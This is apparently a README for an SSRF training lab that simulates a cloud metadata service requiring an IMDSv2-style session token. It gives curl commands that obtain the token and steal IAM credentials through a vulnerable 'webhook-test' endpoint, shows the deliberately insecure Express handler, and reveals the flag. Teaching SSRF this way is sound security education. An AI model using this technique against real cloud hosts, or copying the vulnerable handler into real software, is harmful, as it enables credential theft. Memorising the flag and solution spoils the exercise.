# Cloud Metadata SSRF — Medium

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Medium — IMDSv2-style token required, but you can control method + headers

## Real-World Context

AWS introduced IMDSv2 in 2019 specifically to kill naive SSRF-to-
metadata attacks: instead of a plain GET working, you now have to PUT
to a token endpoint first, then present that token on every subsequent
call. It's a genuinely strong mitigation against *simple* SSRF — but
it only helps if the attacker is limited to controlling a URL with a
fixed GET request. The moment a vulnerable feature lets an attacker
control HTTP method and headers too (common in "API testing"/"custom
webhook"/"request replay" tools), the entire token dance can be
performed *through* the SSRF, start to finish.

## Objective

The metadata service now requires a session token (`X-Metadata-Token`
header), obtained via `PUT /latest/api/token`. CloudNotes' link
previewer is now a full custom request tester — method, URL, and
headers all controllable. Complete the full handshake through it.

Flag: in the stolen credentials — `FLAG{cloud_metadata_imdsv2_bypass_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12302
```

Visit: `http://localhost:12302`

## Tools to Use

- **Burp Suite** (Repeater) — three sequential requests, chaining the
  token from each response into the next
- **curl** / **python3** — to parse the token out of each response

## Hints

1. Confirm a plain GET to the credentials endpoint now fails with 401 —
   it wants a token.
2. `PUT /latest/api/token` is how you get one — your request tester
   lets you choose PUT as the method.
3. Take the token from that response and pass it as the
   `X-Metadata-Token` header on your next request — your tester lets
   you set arbitrary headers too.

## Curl Hints

```bash
# Acquire a token through the SSRF:
curl -s -X POST http://localhost:12302/webhook-test \
  -H "Content-Type: application/json" \
  -d '{"method":"PUT","url":"http://localhost:19302/latest/api/token"}'

# Use that token (substitute it below) to fetch credentials:
curl -s -X POST http://localhost:12302/webhook-test \
  -H "Content-Type: application/json" \
  -d '{"method":"GET","url":"http://localhost:19302/latest/meta-data/iam/security-credentials/CloudNotesInstanceRole","headers":"{\"X-Metadata-Token\":\"<token from previous step>\"}"}'
```

## What's Actually Happening (read after solving)

```js
app.post('/webhook-test', async (req, res) => {
  const { url, method, headers } = req.body || {};   // 🚨 all three attacker-controlled
  const r = await fetch(url, { method: method || 'GET', headers: parsedHeaders });
});
```

IMDSv2's real-world protection assumes the attacker's capability looks
like "I can make you fetch *a URL*" — the most common SSRF shape by
far. It does nothing against an attacker who can make you fetch a URL
*with a chosen method and headers*, because at that point the attacker
can simply replay the exact legitimate handshake the metadata service
expects. The lesson generalizes: a defense should be evaluated against
the attacker's actual capability, not the capability you assumed they'd
have when you designed it.
